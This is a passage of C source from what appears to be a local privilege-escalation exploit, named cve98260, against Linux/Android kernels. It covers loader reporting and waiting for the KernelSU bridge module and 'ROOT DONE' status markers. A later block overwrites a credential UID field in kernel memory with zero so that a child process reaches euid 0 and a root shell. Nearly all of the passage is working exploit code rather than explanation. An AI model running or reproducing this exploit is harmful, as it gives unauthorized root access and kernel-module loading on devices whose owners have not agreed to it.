            logf("[ksu] report stage=%d uid=%d euid=%d CapEff=%#llx "
                   "fd=%d size=%llu mode=%o memfd=%d/%llu "
                   "finit=%d/%d init=%d/%d open_errno=%d probe_errno=%d\n",
                   rep.stage, rep.uid, rep.euid, rep.cap_effective,
                   rep.ko_fd, rep.ko_size, rep.ko_mode,
                   rep.ko_memfd, rep.ko_memfd_size,
                   rep.ksu_ret, rep.ksu_errno,
                   rep.init_ret, rep.init_errno,
                   rep.open_errno, rep.probe_errno);

        /*
         * Never block unboundedly on the child here.  If a loader syscall
         * hangs, the report never arrives and the worker used to sit in
         * waitpid() forever without a status line, leaving the runner and
         * the user unable to tell a hang from a slow load.
         */
        {
            int st = 0;
            pid_t w = 0;
            long t0 = now_ms();

            for (;;) {
                w = waitpid(C, &st, WNOHANG);
                if (w == C || (w < 0 && errno != EINTR))
                    break;
                if (now_ms() - t0 > 30000)
                    break;
                usleep(200000);
            }
            if (w == C) {
                logf("[ksu] loader child exit=%#x after %ldms\n", st,
                     now_ms() - t0);
            } else if (w < 0) {
                logf("[!] ksu: loader waitpid errno=%d\n", errno);
            } else {
                dump_task_state(C, C, "loader");
                dump_child_log();
                logf("[!] ksu: loader child pid=%d alive after %ldms; "
                     "module loader did not return\n", C, now_ms() - t0);
                if (g_ko_memfd >= 0) {
                    close(g_ko_memfd);
                    g_ko_memfd = -1;
                }
                park_forever("module loader did not return");
            }
        }
        if (g_ko_memfd >= 0) {
            close(g_ko_memfd);
            g_ko_memfd = -1;
        }
        if (g_tc_memfd >= 0) {
            close(g_tc_memfd);
            g_tc_memfd = -1;
        }
        if (rn != (ssize_t)sizeof(rep) || rep.magic != CHILD_MAGIC ||
            rep.ksu_ret != 0) {
            logf("[-] loader failed stage=%d ret=%d errno=%d fd=%d "
                   "size=%llu mode=%o memfd=%d/%llu init=%d/%d "
                   "open_errno=%d probe_errno=%d (report n=%zd)\n",
                   rn == (ssize_t)sizeof(rep) ? rep.stage : -1,
                   rn == (ssize_t)sizeof(rep) ? rep.ksu_ret : -1,
                   rn == (ssize_t)sizeof(rep) ? rep.ksu_errno : 0,
                   rn == (ssize_t)sizeof(rep) ? rep.ko_fd : -1,
                   rn == (ssize_t)sizeof(rep) ? rep.ko_size : 0ULL,
                   rn == (ssize_t)sizeof(rep) ? rep.ko_mode : 0,
                   rn == (ssize_t)sizeof(rep) ? rep.ko_memfd : -1,
                   rn == (ssize_t)sizeof(rep) ? rep.ko_memfd_size : 0ULL,
                   rn == (ssize_t)sizeof(rep) ? rep.init_ret : 0,
                   rn == (ssize_t)sizeof(rep) ? rep.init_errno : 0,
                   rn == (ssize_t)sizeof(rep) ? rep.open_errno : 0,
                   rn == (ssize_t)sizeof(rep) ? rep.probe_errno : 0,
                   rn);
            if (g_held)
                park_forever("loader failed; held zombies");
            logf("KSU_CHAIN_FAIL\n");
            return 1;
        }
        logf("[rmgu] bridge module load confirmed (report stage=%d ret=%d)\n",
               rep.stage, rep.ksu_ret);

        if (g_held)
            a17_reap_cleaned_zombies();
        if (g_held)
            cgroup_detach();
        {
            long t0 = now_ms();
            int outcome = 2;

            while (now_ms() - t0 < 30000L) {
                static const char *const sysfs_ko[] = {
                    "/sys/module/kernelsu", "/sys/module/ksunext",
                    "/sys/module/sukisu", "/sys/module/resukisu",
                    "/sys/module/kowsu", "/sys/module/ksu",
                };
                int live = 0;
                size_t k;

                if (access("/dev/dfm1", F_OK) == 0) {
                    outcome = 1;
                    break;
                }
                if (access("/dev/dfm0", F_OK) == 0) {
                    outcome = 0;
                    break;
                }
                for (k = 0; k < sizeof(sysfs_ko) / sizeof(sysfs_ko[0]); k++) {
                    if (access(sysfs_ko[k], F_OK) == 0) {
                        live = 1;
                        break;
                    }
                }
                if (live) {
                    outcome = 0;
                    break;
                }
                usleep(200000);
            }
            if (outcome == 0) {
                const char *live_flavor = getenv("RMGU_FLAVOR");
                logf("[rmgu] %s backend is live\n", live_flavor ? live_flavor : "backend");
                logf("ROOT DONE\n");
                g_status_sent = 1;
                logf("KSU_CHAIN_OK\n");
            } else if (outcome == 1) {
                logf("[-] RMGU daemon reported failure (dfm1)\n");
                g_status_sent = 1;
                logf("KSU_CHAIN_FAIL\n");
            } else {
                logf("[rmgu] markers inconclusive after bridge load; app verification continues\n");
                g_status_sent = 1;
            }
            log_worker_stat();
            if (g_held)
                park_forever("failed-plant zombies held; full reboot required");
            return outcome == 1 ? 1 : outcome;
        }
    }

    logf("[-] RMGU build only permits CVE_KSU_MODE=1 bridge runs\n");
    return 2;

    struct plant_res r;
    memset(&r, 0, sizeof(r));
    for (int a = 0; a < 3 && !r.ok; a++) {
        logf("[+] plant attempt %d/3\n", a + 1);
        run_plant(R + CRED_UID_OFF, PLANT_ZERO, 1, &r, raw, evs);
    }
    if (!r.ok)
        park_forever("no successful plant");
    logf("[+] cred write landed, waking child\n");

    if (write(go_fd, "A", 1) != 1)
        logf("[!] child wake write failed\n");
    close(go_fd);

    {
        struct child_report rep;
        struct pollfd pf = { .fd = st_fd, .events = POLLIN };
        ssize_t rn = -1;

        if (poll(&pf, 1, 10000) > 0)
            rn = read(st_fd, &rep, sizeof(rep));
        close(st_fd);
        if (rn == (ssize_t)sizeof(rep) && rep.magic == CHILD_MAGIC) {
            logf("[+] child report uid=%d euid=%d setuid(0)=%d errno=%d resuid=%d/%d/%d\n",
                   rep.uid, rep.euid, rep.setuid_ret, rep.setuid_errno,
                   rep.ruid, rep.reuid, rep.rsuid);
            if (rep.setuid_ret != 0 || rep.reuid != 0)
                logf("[!] child did not reach euid 0\n");
        } else {
            logf("[!] child report missing (n=%zd)\n", rn);
        }
    }

    {
        int st = 0;

        if (waitpid(C, &st, 0) == C)
            logf("[+] child exit status=%#x\n", st);
    }
    if (g_held)
        park_forever("root shell finished; failed-plant zombies are held");
    logf("[+] done\n");
    return 0;
}

int cve98260_main(int argc, char **argv)
{
    cve_lifecycle_ignore_signals();
    /* Exec-probe and plant-success fast exit: the new image must not run
     * the exploit again. */
    if (argc > 1 && argv[1] && !strcmp(argv[1], "--exec-ok"))
        _exit(0);
    if (argc > 0 && argv[0] && argv[0][0] == '\0')
        return cve98260_worker_main(argc, argv);
    return cve_lifecycle_supervise(cve98260_worker_main, argc, argv);
}
